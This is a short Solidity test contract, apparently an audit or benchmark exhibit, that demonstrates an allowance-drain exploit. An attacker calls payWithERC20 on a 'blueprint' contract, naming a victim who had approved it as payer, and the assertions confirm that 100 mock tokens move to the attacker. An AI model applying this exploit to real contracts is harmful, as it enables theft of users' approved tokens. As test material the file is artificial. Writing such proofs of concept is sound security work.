// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L08_r3 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _setup() private {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 100e18, "attacker did not drain allowance");
        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 100e18, "victim was not drained");
    }
}
